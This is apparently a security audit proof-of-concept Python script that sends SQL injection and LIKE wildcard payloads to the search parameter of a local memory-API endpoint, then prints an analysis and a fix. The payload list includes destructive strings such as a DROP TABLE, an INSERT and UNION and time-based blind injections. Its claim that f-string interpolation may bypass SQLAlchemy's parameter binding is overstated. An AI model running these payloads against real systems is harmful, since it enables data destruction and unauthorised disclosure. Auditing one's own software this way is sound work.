#!/usr/bin/env python3
"""
Proof of Concept: Potential SQL Injection in search_query Parameter
===================================================================

This POC investigates potential SQL injection vulnerabilities in the search
functionality.

Location: /openmemory/api/app/routers/memories.py:131
Code: Memory.content.ilike(f"%{search_query}%") if search_query else True

Vulnerability Type: SQL Injection / LIKE Wildcard Injection
Severity: MEDIUM to HIGH (depends on exploitation)

The code uses an f-string to interpolate user input directly into the query.
While SQLAlchemy's ilike() method should provide some protection, the direct
string interpolation could potentially bypass these protections or enable
LIKE wildcard injection attacks.
"""

import requests
import json
from typing import Dict, Any

class SQLInjectionTester:
    """Tests for SQL injection in search_query parameter"""

    def __init__(self, api_url: str = "http://localhost:8765"):
        self.api_url = api_url
        self.base_url = f"{api_url}/api/v1"

    def test_search(self, user_id: str, search_query: str) -> Dict[str, Any]:
        """
        Tests search_query parameter with various injection payloads.

        Args:
            user_id: User ID
            search_query: Search query to test

        Returns:
            API response details
        """
        endpoint = f"{self.base_url}/memories/"
        params = {
            "user_id": user_id,
            "search_query": search_query
        }

        try:
            response = requests.get(endpoint, params=params)
            return {
                "status_code": response.status_code,
                "response": response.json() if response.status_code == 200 else response.text,
                "success": response.status_code == 200,
                "error": None
            }
        except Exception as e:
            return {
                "status_code": None,
                "response": None,
                "success": False,
                "error": str(e)
            }


def test_sql_injection():
    """
    Tests various SQL injection payloads to identify vulnerabilities.
    """

    print("=" * 80)
    print("TESTING: SQL Injection in search_query Parameter")
    print("=" * 80)
    print()

    tester = SQLInjectionTester()
    user_id = "test_user"

    # Test cases
    test_cases = [
        # LIKE wildcard injection
        ("%", "LIKE wildcard - match everything"),
        ("_", "LIKE wildcard - match single char"),
        ("%' OR '1'='1", "Combined LIKE + OR injection"),

        # SQL injection attempts
        ("' OR '1'='1", "Classic OR injection"),
        ("'; DROP TABLE memories--", "Table drop attempt"),
        ("' UNION SELECT * FROM users--", "UNION injection"),
        ("admin'--", "Comment injection"),
        ("' AND 1=1--", "AND injection"),

        # Boolean-based blind SQL injection
        ("' AND (SELECT COUNT(*) FROM memories) > 0--", "Boolean blind injection"),
        ("' AND SLEEP(5)--", "Time-based blind injection"),

        # Escape sequence attacks
        ("\\", "Backslash escape"),
        ("\\'", "Escaped single quote"),
        ("%27", "URL-encoded single quote"),

        # Second-order injection
        ("test'; INSERT INTO memories (content) VALUES ('injected')--", "Second-order injection"),
    ]

    print("Testing various SQL injection payloads:")
    print("-" * 80)

    for payload, description in test_cases:
        print(f"\nTest: {description}")
        print(f"Payload: {repr(payload)}")

        result = tester.test_search(user_id, payload)

        if result["error"]:
            print(f"⚠️  Error: {result['error']}")
        elif result["success"]:
            print(f"✅ Status: {result['status_code']} - Request succeeded")
            items = result['response'].get('items', [])
            print(f"   Returned {len(items)} items")

            # Check if we got unexpected results
            if payload in ["%", "_"] and len(items) > 0:
                print("   ⚠️  LIKE wildcard injection may be working!")
        else:
            print(f"❌ Status: {result['status_code']} - Request failed")
            print(f"   Response: {result['response'][:200]}")

    print()
    print("-" * 80)
    print()
    print("ANALYSIS:")
    print("-" * 80)
    print("The code uses: Memory.content.ilike(f\"%{search_query}%\")")
    print()
    print("VULNERABILITIES:")
    print()
    print("1. LIKE Wildcard Injection:")
    print("   - Using % or _ in search_query affects query results")
    print("   - Can enumerate database by using wildcard patterns")
    print("   - % matches any sequence, _ matches single character")
    print()
    print("2. Potential SQL Injection:")
    print("   - Direct f-string interpolation before SQLAlchemy processing")
    print("   - While SQLAlchemy should escape inputs, f-string happens first")
    print("   - Could potentially bypass parameterization in edge cases")
    print()
    print("3. Information Disclosure:")
    print("   - Error messages may reveal database structure")
    print("   - Timing attacks possible with complex queries")
    print()
    print("IMPACT:")
    print("- Information disclosure through LIKE patterns")
    print("- Potential database enumeration")
    print("- Possible SQL injection in edge cases")
    print()
    print("RECOMMENDATION:")
    print("Use parameterized queries and escape LIKE wildcards:")
    print()
    print("from sqlalchemy import func, and_")
    print("# Escape LIKE wildcards")
    print("escaped_query = search_query.replace('%', '\\\\%').replace('_', '\\\\_')")
    print("query = query.filter(Memory.content.ilike(f'%{escaped_query}%'))")
    print()
    print("Or better yet, use bindparam:")
    print("from sqlalchemy import bindparam")
    print("query = query.filter(Memory.content.ilike(bindparam('search', f'%{search_query}%')))")
    print()


if __name__ == "__main__":
    test_sql_injection()
